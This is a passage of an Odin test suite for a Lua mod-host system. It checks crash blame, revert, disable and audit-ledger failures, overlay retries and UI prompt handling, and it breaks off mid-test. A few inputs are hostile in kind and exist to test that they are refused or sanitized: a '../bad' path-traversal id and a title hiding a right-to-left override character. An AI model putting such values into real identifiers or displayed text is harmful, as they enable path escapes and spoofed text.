	testing.expect_value(t, mod_status(mod_host.mods["m1"]), Mod_Status.Disabled_Blame)
	testing.expect_value(t, mod_status(mod_host.mods["m2"]), Mod_Status.Loaded)
	testing.expect_value(t, mod_host.mods["m2"].error_count, 1)
	testing.expect_value(t, len(mod_host.hosts), 0)
	mh_check(t, "after_shared_crash")
	hit += {.Shared_Crash_No_UAF}

	// 7. Revert (shared-host token stays revoked, no-backup vs with-backup) + holds persist across restart.
	for id in ([]string{"mod_a", "mod_b", "m_rev_bak"}) {
		testing.expect(t, run_command(Mod_Propose{id = id, manifest_toml = mh_toml(id), init_lua = "return 'v1'\n"}, ui).ok)
	}
	testing.expect(t, run_command(Mod_Propose{id = "m_rev_bak", manifest_toml = mh_toml("m_rev_bak", ver = "2.0"), init_lua = "return 'v2'\n"}, ui).ok)
	mh_add_inert_host(true, "mod_a", "mod_b")
	tid_a, has_a := socket_mod_token_id_for_test("mod_a")
	testing.expect(t, has_a && tid_a != 0)
	r_nb := run_command(Mod_Revert{id = "mod_a"}, ui)
	testing.expect(t, r_nb.ok && strings.contains(r_nb.data, `"reverted":false`) && mod_status(mod_host.mods["mod_a"]) == .Disabled)
	_, has_a_after := socket_mod_token_id_for_test("mod_a")
	_, has_b_after := socket_mod_token_id_for_test("mod_b")
	testing.expect(t, !has_a_after && has_b_after, "reverted shared mod must stay revoked while sibling runs")

	r_wb := run_command(Mod_Revert{id = "m_rev_bak"}, ui)
	testing.expect(t, r_wb.ok && strings.contains(r_wb.data, `"reverted":true`))
	lua_disk, rerr := os.read_entire_file(fmt.tprintf("%s/mods/m_rev_bak/init.lua", fx.dir), context.temp_allocator)
	testing.expect(t, rerr == nil && string(lua_disk) == "return 'v1'\n")

	mh_cold_restart(fx.dir)
	testing.expect_value(t, mod_host.mods["hold_dis"].hold, Mod_Hold.Disabled)
	testing.expect_value(t, mod_host.mods["hold_blm"].hold, Mod_Hold.Blamed)
	testing.expect_value(t, mod_host.mods["mod_a"].hold, Mod_Hold.Disabled)
	testing.expect_value(t, mod_host.mods["m_rev_bak"].hold, Mod_Hold.Disabled)
	mh_check(t, "end_crash_blame_revert")
	hit += {.Revert_Shared_And_Restart}

	for w in Witness do testing.expectf(t, w in hit, "witness %v never executed", w)
}

// ---- 4. Disable audit failure, partial Disable All, full ledger preservation, and dirty metrics ----

@(test)
mod_disable_audit_ledger_and_dirty_metrics :: proc(t: ^testing.T) {
	fx, alloc := mh_fx_init(t, "disable-audit", with_overlays = true)
	context.allocator = alloc

	Witness :: enum {
		Auth_And_Id_Refused, Single_Ledger_Fail, All_Revoke_Before_Audit,
		Save_Fail_Warnings, Full_Ledger_Preserved, Full_Ledger_Partial_Room,
		Dirty_Metrics_Debounce_And_Flush,
	}
	hit: bit_set[Witness]
	ui := Caller{kind = .UI}

	for id in ([]string{"first", "second"}) {
		testing.expect(t, run_command(Mod_Propose{id = id, manifest_toml = mh_toml(id, caps = `"display", "harness_overlay"`, ver = "1"), init_lua = "return 1"}, ui).ok)
		testing.expect(t, run_command(Mod_Approve{id = id}, ui).ok)
		mh_add_inert_host(false, id)
	}
	tid, live := socket_mod_token_id_for_test("first")
	testing.expect(t, live)
	mc := Caller{kind = .Mod, mod_id = "first", mod_caps = {.Display, .Harness_Overlay}, mod_token_id = tid}
	action := Mod_Register_Action{action_id = "ping", title = "Ping"}
	overlay := Harness_Overlay_Set{harness = .Pi, row_id = "pi-subagents", min_version = "0.92.0"}
	testing.expect(t, run_command(action, mc).ok && run_command(overlay, mc).ok)

	// 1. Auth & invalid-id refusals leave state untouched.
	one := Mod_Disable{id = "first"}
	all := Mod_Disable{all = true}
	testing.expect(t, !run_command(one, mc).ok && !run_command(all, {kind = .Control}).ok)
	testing.expect(t, !run_command(Mod_Disable{id = "missing"}, ui).ok && !run_command(Mod_Disable{id = "../bad"}, ui).ok)
	testing.expect(t, mod_should_run(mod_host.mods["first"]))
	hit += {.Auth_And_Id_Refused}

	// 2. Single disable under ledger write failure revokes access, persists hold, warns cleanly.
	before := run_command(Ledger_List{}, ui).data
	ledger_write_fail_hook = proc() -> bool {return true}
	r := run_command(one, {kind = .UI, web = true})
	ledger_write_fail_hook = nil
	testing.expect(t, r.ok && r.error == "")
	testing.expect_value(t, r.data, `{"id":"first","status":"disabled","warning":"Disabled. Not recorded in Undo history."}`)
	testing.expect(t, !run_command(action, mc).ok && !mod_should_run(mod_host.mods["first"]) && mod_should_run(mod_host.mods["second"]))
	testing.expect_value(t, len(mod_host.hosts), 1)
	testing.expect_value(t, len(state.mod_actions), 0)
	testing.expect_value(t, json_path(run_command(Harness_Overlay_List{}, ui).data, "total"), "0")
	testing.expect_value(t, run_command(Ledger_List{}, ui).data, before)
	mh_cold_restart(fx.dir, reset_ledger = true)
	testing.expect_value(t, run_command(Ledger_List{}, ui).data, before)
	testing.expect(t, mod_host.mods["first"].hold == .Disabled && mod_should_run(mod_host.mods["second"]))
	mh_check(t, "after_single_ledger_fail")
	hit += {.Single_Ledger_Fail}

	// 3. Disable All: hook verifies every mod lost tokens/actions/hosts/overlays BEFORE audit I/O.
	testing.expect(t, run_command(Mod_Approve{id = "first"}, ui).ok)
	mc.mod_token_id, live = socket_mod_token_id_for_test("first")
	testing.expect(t, live && run_command(action, mc).ok && run_command(overlay, mc).ok)
	append(&mod_host.hosts, Mod_Host_Proc{keepalive_fd = -1})
	ledger_write_fail_hook = proc() -> bool {
		ledger_write_fail_hook = nil
		for id in mod_host.mods do if _, ok := socket_mod_token_id_for_test(id); ok do return false
		overlays, _ := apply_harness_overlay_list({})
		return len(state.mod_actions) == 0 && len(mod_host.hosts) == 0 && json_path(overlays.data, "total") == "0"
	}
	ra := run_command(all, ui)
	testing.expect(t, ra.ok && ra.error == "")
	testing.expect_value(t, ra.data, `{"disabled":"all","warning":"All mods disabled. Undo history incomplete."}`)
	mh_cold_restart(fx.dir, reset_ledger = true)
	testing.expect_value(t, len(mod_host.mods), 2)
	for _, m in mod_host.mods do testing.expect(t, m.hold == .Disabled && !mod_should_run(m))
	testing.expect_value(t, strings.count(run_command(Ledger_List{}, ui).data, `"action":"paused"`), 1)
	testing.expect_value(t, run_command(all, ui).data, `{"disabled":"all"}`)
	testing.expect_value(t, run_command(one, ui).data, `{"id":"first","status":"disabled"}`)
	ledger_reset(fx.dir)
	testing.expect_value(t, strings.count(run_command(Ledger_List{}, ui).data, `"action":"paused"`), 4)
	hit += {.All_Revoke_Before_Audit}

	// 4. Failed hold save warnings (single & combined with ledger failure).
	spath := mod_state_path()
	_ = os.remove(spath)
	testing.expect(t, os.make_directory_all(spath) == nil)
	testing.expect_value(t, json_path(run_command(one, ui).data, "warning"), "Disabled. May not stay disabled after restart.")
	ledger_write_fail_hook = proc() -> bool {return true}
	testing.expect_value(t, json_path(run_command(all, ui).data, "warning"), "All mods disabled. Undo history incomplete. May not stay disabled after restart.")
	ledger_write_fail_hook = nil
	_ = os.remove_all(spath)
	hit += {.Save_Fail_Warnings}

	// 5. Full ledger at 24,511 structural separators preserves file & backup; freeing shape budget updates existing only.
	b := strings.builder_make(context.temp_allocator)
	strings.write_string(&b, `{"v":1,"next_change_id":512,"entries":[`)
	for i in 0 ..< LEDGER_MAX_ENTRIES {
		if i > 0 do strings.write_byte(&b, ',')
		id := i == 0 ? "mod:first" : fmt.tprintf("memory:%d", i)
		fmt.sbprintf(&b, `{{"id":"%s","kind":"mod","path":"/test","hash":"%s","status":"out_of_band","who":"user","why":"","diff_summary":"","prev_hash":"","prev_snapshot_path":"","snapshot_path":"%d.bak","last_oob":"missing","pre_oob_status":"pending","ts":1,"change_id":%d}}`, id, LEDGER_REMOVED_HASH, i, i+1)
	}
	strings.write_string(&b, `],"changes":[`)
	for i in 1 ..< LEDGER_MAX_CHANGES {
		if i > 1 do strings.write_byte(&b, ',')
		group := i <= 41 ? fmt.tprintf(`,"linked_change_id":%d,"group_id":2`, LEDGER_LINK_POISON) : ""
		fmt.sbprintf(&b, `{{"change_id":%d,"entry_id":"memory:%d","kind":"mod","action":"recorded","who":"user","why":"","diff_summary":"","ts":1,"undoable":false%s}}`, i+1, i, group)
	}
	strings.write_string(&b, `]}`)
	body := strings.to_string(b)
	_, pok, pwhy := ledger_parse(body, context.temp_allocator)
	if !testing.expect(t, pok, pwhy) do return
	lpath := ledger_file_path()
	backup := fmt.tprintf("%s/%s/0.bak", fx.dir, LEDGER_BACKUPS_DIR)
	testing.expect(t, tk_write(lpath, body) && tk_write(backup, "original"))
	ledger_reset(fx.dir)
	before_full := run_command(Ledger_List{}, ui).data
	for id in ([]string{"second", "first"}) {
		rd := run_command(Mod_Disable{id = id}, ui)
		testing.expect(t, rd.ok && json_path(rd.data, "warning") == "Disabled. Not recorded in Undo history.")
		testing.expect(t, mod_host.mods[id].hold == .Disabled && run_command(Ledger_List{}, ui).data == before_full)
		raw, rerr := os.read_entire_file(lpath, context.temp_allocator)
		testing.expect(t, rerr == nil && string(raw) == body)
		ledger_reset(fx.dir)
		testing.expect_value(t, run_command(Ledger_List{}, ui).data, before_full)
	}
	bak, berr := os.read_entire_file(backup, context.temp_allocator)
	testing.expect(t, berr == nil && string(bak) == "original")
	hit += {.Full_Ledger_Preserved}

	room, _ := strings.replace_all(body, `,"group_id":2`, "", context.temp_allocator)
	testing.expect(t, tk_write(lpath, room))
	ledger_reset(fx.dir)
	r_room := run_command(Mod_Disable{all = true}, ui)
	testing.expect(t, r_room.ok && json_path(r_room.data, "warning") == "All mods disabled. Undo history incomplete.")
	ledger_reset(fx.dir)
	ltxt := run_command(Ledger_List{}, ui).data
	testing.expect(t, strings.contains(ltxt, `"entry_id":"mod:first"`) && !strings.contains(ltxt, "mod:second"))
	testing.expect_value(t, run_command(Mod_Disable{id = "first"}, ui).data, `{"id":"first","status":"disabled"}`)
	hit += {.Full_Ledger_Partial_Room}

	// 6. Unrelated dirty metrics survive save failure (private_dir regular file & atomic-write directory), debounce, then flush.
	_ = os.remove(lpath)
	ledger_reset(fx.dir)
	testing.expect(t, run_command(Mod_Approve{id = "first"}, ui).ok && run_command(Mod_Approve{id = "second"}, ui).ok)
	blocked := fmt.tprintf("%s/blocked", fx.dir)
	testing.expect(t, os.make_directory_all(fmt.tprintf("%s/%s", blocked, MOD_STATE_FILE)) == nil)
	for bad in ([]string{mod_state_path(), blocked}) {
		mod_host_record_use("second", 17)
		uses := mod_host.mods["second"].use_count
		base := mod_host.dir_override
		mod_host.dir_override = bad
		mod_host.last_metrics_save = {}
		rd := run_command(Mod_Disable{id = "first"}, ui)
		mod_host.dir_override = base
		testing.expect(t, rd.ok && strings.contains(rd.data, "restart") && mod_host.metrics_dirty && mod_host.last_metrics_save != {})
		mod_host_tick()
		testing.expect(t, mod_host.metrics_dirty, "failed writes are debounced")
		mod_host_flush_metrics()
		testing.expect(t, !mod_host.metrics_dirty)
		mh_cold_restart(fx.dir)
		testing.expect_value(t, mod_host.mods["second"].use_count, uses)
		testing.expect(t, mod_should_run(mod_host.mods["second"]) && !mod_should_run(mod_host.mods["first"]))
	}
	mh_check(t, "end_disable_audit")
	hit += {.Dirty_Metrics_Debounce_And_Flush}

	for w in Witness do testing.expectf(t, w in hit, "witness %v never executed", w)
}

@(private = "file")
mh_reset_overlay_case :: proc(fx: Mh_Fx, dial := Safety_Dial.Free) {
	memory_write_set_fail_hook(nil)
	ledger_write_fail_hook = nil
	mod_host_reset()
	ledger_reset()
	harness_overlays_reset()
	_ = os.remove_all(fx.dir)
	os.make_directory_all(fx.dir)
	ledger_reset(fx.dir)
	harness_overlays_reset(fx.dir)
	mod_host_reset(fx.dir, no_spawn = true)
	state.settings.mods_enabled = true
	state.settings.mods_paused = false
	state.settings.dial_mods = dial
}

// ---- 5. Disable overlay write-failure retry, per-owner isolation, corrupt overlay store, and undo finalization ----

@(test)
mod_disable_overlay_retry_and_undo_isolation :: proc(t: ^testing.T) {
	fx, alloc := mh_fx_init(t, "disable-ov", with_overlays = true, dial = .Free)
	context.allocator = alloc

	Witness :: enum {
		Disable_One_Overlay_Fail, Disable_All_Overlay_Fail, Own_Pending_Retry_Only,
		Unreadable_Empty_Preserved, Unreadable_Blocks_Enable,
		Undo_Unrelated_No_Revive, Held_Finalization_Preserved,
	}
	hit: bit_set[Witness]
	ui := Caller{kind = .UI}
	row, rok := harness_row("pi-subagents")
	testing.expect(t, rok)

	// 1. Both all=false and all=true: overlay write failure, single state write w/ dirty metrics, warm/cold survival, retry, re-enable.
	testing.expect(t, run_command(Mod_Propose{id = "pins", manifest_toml = mh_toml("pins", caps = `"harness_overlay"`, ver = "1"), init_lua = "return 1"}, ui).ok)
	testing.expect(t, run_command(Harness_Overlay_Set{harness = .Pi, row_id = row.id, min_version = "0.90.0"}, ui).ok)
	for all in ([]bool{false, true}) {
		testing.expect(t, run_command(Mod_Approve{id = "pins"}, ui).ok)
		mc := Caller{kind = .Mod, mod_id = "pins", mod_caps = {.Harness_Overlay}}
		testing.expect(t, run_command(Harness_Overlay_Set{
			harness = .Pi, row_id = row.id, min_version = "0.95.0",
			status_rules = {{match_text = "CHECK", target_status = .Permission}},
		}, mc).ok)
		testing.expect_value(t, harness_effective_row(row).min_version, "0.95.0")
		_, active := harness_overlay_eval_status(.Pi, .Idle, "CHECK")
		testing.expect(t, active && mod_host.metrics_dirty)

		memory_write_set_fail_hook(mh_block_overlays)
		seq := mod_host.tmp_seq
		uses := mod_host.mods["pins"].use_count
		dis := Mod_Disable{id = "pins", all = all}
		r := run_command(dis, ui)
		testing.expect(t, r.ok && r.error == "")
		testing.expect_value(t, json_path(r.data, "warning"), all ? "All mods disabled. Overlay removal not saved." : "Disabled. Overlay removal not saved.")
		testing.expect(t, mod_host.tmp_seq - seq == 1, "one mod-state write includes dirty metrics")
		testing.expect_value(t, run_command(dis, ui).data, r.data)
		for cold in ([]bool{false, true}) {
			if cold do mh_cold_restart(fx.dir, dial = .Free, reset_overlays = true)
			testing.expect(t, !mod_should_run(mod_host.mods["pins"]) && mod_host.mods["pins"].use_count == uses)
			testing.expect_value(t, harness_effective_row(row).min_version, "0.90.0")
			_, matched := harness_overlay_eval_status(.Pi, .Idle, "CHECK")
			testing.expect(t, !matched)
		}
		memory_write_set_fail_hook(nil)
		retried := run_command(dis, ui)
		testing.expect(t, retried.ok && !strings.contains(retried.data, "warning"))
		memory_write_set_fail_hook(mh_block_overlays)
		testing.expect(t, run_command(Mod_Approve{id = "pins"}, ui).ok)
		mh_cold_restart(fx.dir, dial = .Free, reset_overlays = true)
		testing.expect(t, mod_should_run(mod_host.mods["pins"]) && harness_effective_row(row).min_version == "0.90.0")
		memory_write_set_fail_hook(nil)
		hit += all ? {.Disable_All_Overlay_Fail} : {.Disable_One_Overlay_Fail}
	}
	mh_check(t, "after_overlay_retry_loop")

	// 2. Enable retries ONLY own pending overlay removal; unrelated Disable doesn't publish it; unreadable store preserved.
	mh_reset_overlay_case(fx)
	for id in ([]string{"pins", "other"}) {
		testing.expect(t, run_command(Mod_Propose{id = id, manifest_toml = mh_toml(id, created_by = "agent", caps = `"harness_overlay"`, ver = "1"), init_lua = "return 1"}, {kind = .Control}).ok)
	}
	mc := Caller{kind = .Mod, mod_id = "pins", mod_caps = {.Harness_Overlay}}
	testing.expect(t, run_command(Harness_Overlay_Set{harness = .Pi, row_id = row.id, min_version = "0.95.0"}, mc).ok)
	memory_write_set_fail_hook(mh_block_overlays)
	testing.expect(t, run_command(Mod_Disable{id = "pins"}, ui).ok)
	state.settings.dial_mods = .Strict
	rp := mod_host.mods["pins"]
	testing.expect(t, run_command(Mod_Propose{id = "pins", manifest_toml = rp.approved.toml_src, init_lua = "return 2"}, {kind = .Control}).ok)
	old_h := strings.clone(rp.approved.hash, context.temp_allocator)
	cand_h := strings.clone(rp.candidate.hash, context.temp_allocator)
	testing.expect(t, old_h != "" && cand_h != "" && cand_h != old_h)
	memory_write_set_fail_hook(nil)
	testing.expect_value(t, run_command(Mod_Disable{id = "other"}, ui).data, `{"id":"other","status":"disabled"}`)
	memory_write_set_fail_hook(mh_block_overlays)
	testing.expect(t, run_command(Mod_Approve{id = "other"}, ui).ok)
	for h in ([]string{old_h, cand_h}) {
		ref := run_command(Mod_Approve{id = "pins", hash = h}, ui)
		testing.expect(t, !ref.ok && strings.contains(ref.error, "overlay removal") && strings.contains(ref.error, "retry Enable"))
		testing.expect(t, rp.hold == .Disabled && rp.approved.hash == old_h && rp.has_candidate && rp.candidate.hash == cand_h)
	}
	memory_write_set_fail_hook(nil)
	testing.expect(t, run_command(Mod_Approve{id = "pins", hash = old_h}, ui).ok)
	testing.expect(t, mod_should_run(rp) && rp.approved.hash == old_h && rp.candidate.hash == cand_h)
	harness_overlays_reset(fx.dir)
	testing.expect_value(t, harness_effective_row(row).min_version, row.min_version)
	hit += {.Own_Pending_Retry_Only}

	ov_path := fmt.tprintf("%s/%s", fx.dir, HARNESS_OVERLAYS_FILE)
	testing.expect(t, tk_write(ov_path, "not JSON"))
	harness_overlays_reset(fx.dir)
	testing.expect(t, run_command(Mod_Disable{all = true}, ui).ok)
	raw2, rerr2 := os.read_entire_file(ov_path, context.temp_allocator)
	testing.expect(t, rerr2 == nil && string(raw2) == "not JSON")
	hit += {.Unreadable_Empty_Preserved}

	// 3. Unreadable overlay file during Disable All blocks Enable ("cannot verify") until restored & purged.
	mh_reset_overlay_case(fx)
	testing.expect(t, run_command(Mod_Propose{id = "pins", manifest_toml = mh_toml("pins", caps = `"harness_overlay"`, ver = "1"), init_lua = "return 1"}, ui).ok)
	testing.expect(t, run_command(Mod_Approve{id = "pins"}, ui).ok)
	testing.expect(t, run_command(Harness_Overlay_Set{harness = .Pi, row_id = row.id, min_version = "0.95.0"}, mc).ok)
	before3, berr3 := os.read_entire_file(ov_path, context.temp_allocator)
	testing.expect(t, berr3 == nil && tk_write(ov_path, "not JSON"))
	r3 := run_command(Mod_Disable{all = true}, ui)
	testing.expect(t, r3.ok && strings.contains(r3.data, "warning") && !mod_should_run(mod_host.mods["pins"]))
	r3a := run_command(Mod_Approve{id = "pins"}, ui)
	testing.expect(t, !r3a.ok && strings.contains(r3a.error, "cannot verify"), r3a.error)
	testing.expect(t, tk_write(ov_path, string(before3)))
	testing.expect(t, !strings.contains(run_command(Harness_Overlay_List{}, ui).data, "pins"))
	testing.expect(t, run_command(Mod_Approve{id = "pins"}, ui).ok)
	harness_overlays_reset(fx.dir)
	testing.expect_value(t, harness_effective_row(row).min_version, row.min_version)
	hit += {.Unreadable_Blocks_Enable}

	// 4. Undo of unrelated UI overlay never restores revoked mod owner.
	mh_reset_overlay_case(fx)
	row4 := mh_seed_active_pin(t, fx)
	memory_write_set_fail_hook(mh_block_overlays)
	testing.expect(t, strings.contains(run_command(Mod_Disable{id = "pins"}, ui).data, "Overlay removal not saved."))
	set_cmd := Harness_Overlay_Set{harness = .Pi, row_id = row4.id, min_version = "0.96.0"}
	testing.expect(t, !run_command(set_cmd, ui).ok)
	memory_write_set_fail_hook(nil)
	testing.expect_value(t, harness_effective_row(row4).min_version, row4.min_version)
	r4 := run_command(set_cmd, ui)
	if !testing.expect(t, r4.ok, r4.error) do return
	testing.expect(t, run_command(Ledger_Undo{id = fmt.tprintf("mod:overlay:%s", json_path(r4.data, "overlay_id"))}, ui).ok)
	harness_overlays_reset(fx.dir)
	testing.expect_value(t, harness_effective_row(row4).min_version, row4.min_version)
	testing.expect(t, !strings.contains(run_command(Harness_Overlay_List{}, ui).data, "pins"))
	hit += {.Undo_Unrelated_No_Revive}

	// 5. Held overlay finalization failure preserves disk file and blocks Enable until undo finishes.
	mh_reset_overlay_case(fx)
	row5 := mh_seed_active_pin(t, fx)
	before5, berr5 := os.read_entire_file(ov_path, context.temp_allocator)
	testing.expect(t, berr5 == nil)
	r5 := run_command(Harness_Overlay_Set{harness = .Pi, row_id = row5.id, min_version = "0.96.0"}, ui)
	if !testing.expect(t, r5.ok, r5.error) do return
	undo5 := Ledger_Undo{id = fmt.tprintf("mod:overlay:%s", json_path(r5.data, "overlay_id"))}
	mh_undo_writes = 0
	ledger_write_fail_hook = proc() -> bool {mh_undo_writes += 1; return mh_undo_writes == 3}
	r5u := run_command(undo5, ui)
	ledger_write_fail_hook = nil
	if !testing.expect(t, !r5u.ok && strings.contains(r5u.error, "finalization"), r5u.error) do return
	r5d := run_command(Mod_Disable{id = "pins"}, ui)
	testing.expect(t, r5d.ok && strings.contains(r5d.data, "Overlay removal not saved.") && !mod_should_run(mod_host.mods["pins"]))
	testing.expect_value(t, harness_effective_row(row5).min_version, row5.min_version)
	testing.expect(t, !run_command(Mod_Approve{id = "pins"}, ui).ok)
	after5, aerr5 := os.read_entire_file(ov_path, context.temp_allocator)
	testing.expect(t, aerr5 == nil && string(after5) == string(before5))
	testing.expect(t, run_command(undo5, ui).ok && run_command(Mod_Approve{id = "pins"}, ui).ok)
	testing.expect_value(t, harness_effective_row(row5).min_version, row5.min_version)
	mh_check(t, "end_overlay_retry")
	hit += {.Held_Finalization_Preserved}

	for w in Witness do testing.expectf(t, w in hit, "witness %v never executed", w)
}

// ---- 6. Mod actions security proof and UI prompt protocol state machine ----

@(test)
mod_actions_and_ui_prompt_protocol :: proc(t: ^testing.T) {
	_, alloc := mh_fx_init(t, "actions-prompt")
	context.allocator = alloc

	Witness :: enum {
		Action_Non_Mod_Refused, Action_Sanitized_UI_Event_Only,
		Prompt_Unprompted_Refused, Prompt_No_Window, Prompt_Hub_Or_Web_No_Window,
		Prompt_Cancel, Prompt_Pick_Accept, Prompt_Timeout, Prompt_Cancel_On_Disable,
	}
	hit: bit_set[Witness]

	// 1. Mod action registration auth, sanitization, and UI-only event emission proof.
	testing.expect(t, !run_command(Mod_Register_Action{action_id = "run", title = "Run"}, {kind = .UI}).ok)
	hit += {.Action_Non_Mod_Refused}

	mc_h := Caller{kind = .Mod, mod_id = "helper", mod_caps = {.Display}}
	r_reg := run_command(Mod_Register_Action{action_id = "ping", title = "Ping\n\u202E", subtitle = "safe"}, mc_h)
	testing.expectf(t, r_reg.ok && len(state.mod_actions) == 1 && state.mod_actions[0].title == "Ping", "reg=%v", r_reg)
	mh_check(t, "after_action_register")

	mh_sec_seen_action = false
	mh_sec_seen_other = false
	mh_prompt_fin = ""
	testing.cleanup(t, proc(_: rawptr) {
		heap := runtime.heap_allocator()
		delete(mh_prompt_fin, heap)
		mh_prompt_fin = ""
	}, nil)

	window.test_event = proc(ev: Event) {
		heap := runtime.heap_allocator()
		#partial switch e in ev {
		case Mod_Action_Event:
			if e.mod_id == "helper" && e.action_id == "ping" do mh_sec_seen_action = true
		case Command_Event:
			if command_type(e.command) != "mod.action" do mh_sec_seen_other = true
		case Finished_Event:
			delete(mh_prompt_fin, heap)
			mh_prompt_fin = strings.clone(e.result.data, heap)
		}
	}
	testing.expect(t, run_command(Mod_Action{mod_id = "helper", action_id = "ping"}, {kind = .UI}).ok)
	testing.expect(t, mh_sec_seen_action && !mh_sec_seen_other, "UI mod.action must emit Mod_Action_Event only")
	hit += {.Action_Sanitized_UI_Event_Only}

	// 2. UI prompt protocol: unprompted refusal -> authorized -> no_window (absent, hub, web) -> cancel -> pick -> timeout -> disable.
	mc_p := Caller{kind = .Mod, mod_id = "prompter", mod_caps = {.Display}}
	mod_host_set_test_window(true)
	testing.expect(t, !run_command(Mod_UI_Prompt{kind = .Input, prompt = "Phishing?"}, mc_p, request_id = 99).ok)
	hit += {.Prompt_Unprompted_Refused}

	testing.expect(t, run_command(Mod_Action{mod_id = "prompter", action_id = "ask"}, {kind = .UI}).ok)
	mod_host_set_test_window(false)
	r_nw := run_command(Mod_UI_Prompt{kind = .Input, prompt = "Name?"}, mc_p, request_id = 100)
	testing.expect(t, r_nw.ok && !r_nw.pending && strings.contains(r_nw.data, `"reason":"no_window"`))
	mh_check(t, "after_no_window")
	hit += {.Prompt_No_Window}

	when TEST_HOOKS {
		mod_host.test_window_set = false
		@(static) other_link: Window_Link
		for web in ([]bool{false, true}) {
			other_link = {hub = !web, web = web}
			old := window_link_swap_for_test(&other_link)
			r_hl := run_command(Mod_UI_Prompt{kind = .Input, prompt = "Name?"}, mc_p, request_id = 200)
			window_link_swap_for_test(old)
			testing.expectf(t, r_hl.ok && !r_hl.pending && strings.contains(r_hl.data, `"reason":"no_window"`), "web %v: %v", web, r_hl)
			testing.expect(t, !mod_host.prompt_wait.active && state.mod_prompt.request_id == 0)
		}
		hit += {.Prompt_Hub_Or_Web_No_Window}
	}

	mod_host_set_test_window(true)
	r_p1 := run_command(Mod_UI_Prompt{kind = .Input, prompt = "Name?"}, mc_p, request_id = 101)
	testing.expect(t, r_p1.ok && r_p1.pending && state.mod_prompt.request_id == 101)
	mh_check(t, "active_input_prompt")
	testing.expect(t, run_command(Mod_UI_Prompt_Reply{request_id = 101, accepted = false}, {kind = .UI}).ok)
	testing.expect(t, strings.contains(mh_prompt_fin, `"reason":"cancelled"`))
	mh_check(t, "after_cancel_prompt")
	hit += {.Prompt_Cancel}

	r_p2 := run_command(Mod_UI_Prompt{kind = .Pick, prompt = "Pick one", items = {"alpha", "beta"}}, mc_p, request_id = 102)
	testing.expect(t, r_p2.ok && r_p2.pending)
	mh_check(t, "active_pick_prompt")
	testing.expect(t, run_command(Mod_UI_Prompt_Reply{request_id = 102, accepted = true, value = "beta"}, {kind = .UI}).ok)
	testing.expect(t, strings.contains(mh_prompt_fin, `"value":"beta"`))
	hit += {.Prompt_Pick_Accept}

	r_p3 := run_command(Mod_UI_Prompt{kind = .Input, prompt = "Slow?", timeout_ms = 5}, mc_p, request_id = 103)
	testing.expect(t, r_p3.ok && r_p3.pending)
	time.sleep(15 * time.Millisecond)
	mod_host_tick()
	testing.expect(t, strings.contains(mh_prompt_fin, `"reason":"timeout"`))
	mh_check(t, "after_timeout_prompt")
	hit += {.Prompt_Timeout}

	testing.expect(t, run_command(Mod_Propose{id = "prompter", manifest_toml = mh_toml("prompter"), init_lua = "return 1\n"}, {kind = .UI}).ok)
	r_p4 := run_command(Mod_UI_Prompt{kind = .Input, prompt = "Cancel on disable?"}, mc_p, request_id = 104)
	testing.expect(t, r_p4.ok && r_p4.pending)
	delete(mh_prompt_fin, alloc); mh_prompt_fin = ""
	testing.expect(t, run_command(Mod_Disable{id = "prompter"}, {kind = .UI}).ok)
	testing.expect(t, !mod_host.prompt_wait.active && state.mod_prompt.request_id == 0 && strings.contains(mh_prompt_fin, `"reason":"cancelled"`))
	mh_check(t, "after_disable_prompt")
	hit += {.Prompt_Cancel_On_Disable}

	for w in Witness {
		when !TEST_HOOKS {
			if w == .Prompt_Hub_Or_Web_No_Window do continue
		}
		testing.expectf(t, w in hit, "witness %v never executed", w)
	}
}

// ---- 7. Real deckhand-mod-host E2E lifecycle (actions, error report, ok reset, syntax reload, keepalive EOF) ----

@(test)
mod_host_e2e_real_binary_lifecycle :: proc(t: ^testing.T) {
	bin, bin_ok := mod_test_require_host_bin(t)
	if !bin_ok do return

	fx, alloc := mh_fx_init(t, "e2e", no_spawn = false, with_socket = true)
	context.allocator = alloc
	mod_host_set_bin_override(bin)

	Witness :: enum { Actions_Registered, Post_Load_On_Error, Ok_Resets_Prior_Errors, Bad_Syntax_Keeps_Pid, Keepalive_EOF_Exits }
	hit: bit_set[Witness]
	ui := Caller{kind = .UI}

	lua_src := `
deck.action({
  id = "ping",
  title = "E2E Ping",
  subtitle = "test action",
  handler = function(ev)
    deck.call("mod.e2e_mod.pong", { from = ev.action_id })
  end
})
deck.action({
  id = "bad_on",
  title = "Trigger post-load deck.on",
  handler = function(ev)
    deck.on("tab.status", function() end)
  end
})
`
	r := run_command(Mod_Propose{id = "e2e_mod", manifest_toml = mh_toml("e2e_mod", caps = `"display", "read_state"`), init_lua = lua_src}, ui)
	testing.expectf(t, r.ok && mod_host_running_count() == 1, "propose e2e_mod failed: %s", r.error)

	dl := time.tick_add(time.tick_now(), 4 * time.Second)
	for time.tick_diff(time.tick_now(), dl) > 0 {
		inbox_drain()
		if len(state.mod_actions) >= 2 do break
		time.sleep(10 * time.Millisecond)
	}
	testing.expectf(t, len(state.mod_actions) >= 2, "expected >=2 registered actions, got %d", len(state.mod_actions))
	mh_check(t, "e2e_registered")
	hit += {.Actions_Registered}

	// Prior crash/error count resets to 0 on the first successful action handler on a fresh host
	// (tests fresh-host report_ok_pending initialization BEFORE any Lua error sets it).
	mod_host.mods["e2e_mod"].error_count = 2
	testing.expect(t, run_command(Mod_Action{mod_id = "e2e_mod", action_id = "ping"}, ui).ok)
	dl_ok := time.tick_add(time.tick_now(), 3 * time.Second)
	for time.tick_diff(time.tick_now(), dl_ok) > 0 {
		inbox_drain()
		if mod_host.mods["e2e_mod"].error_count == 0 do break
		time.sleep(10 * time.Millisecond)
	}
	testing.expect_value(t, mod_host.mods["e2e_mod"].error_count, 0)
	hit += {.Ok_Resets_Prior_Errors}

	// Post-load deck.on throws Lua error reported via mod_report_error.
	testing.expect(t, run_command(Mod_Action{mod_id = "e2e_mod", action_id = "bad_on"}, ui).ok)
	dl2 := time.tick_add(time.tick_now(), 3 * time.Second)
	got_err := false
	for time.tick_diff(time.tick_now(), dl2) > 0 {
		inbox_drain()
		rl := run_command(Mod_List{}, ui)
		if strings.contains(rl.data, `"errors":1`) && strings.contains(rl.data, "during mod load") {
			got_err = true
			break
		}
		time.sleep(10 * time.Millisecond)
	}
	testing.expect(t, got_err, "post-load deck.on error must be reported via mod_report_error")
	hit += {.Post_Load_On_Error}

	// Failed Lua syntax reload keeps the existing working host process running (same pid).
	testing.expect_value(t, len(mod_host.hosts), 1)
	pid_before := mod_host.hosts[0].pid
	_ = os.write_entire_file(fmt.tprintf("%s/mods/e2e_mod/init.lua", fx.dir), transmute([]u8)string("local broken = (\n"))
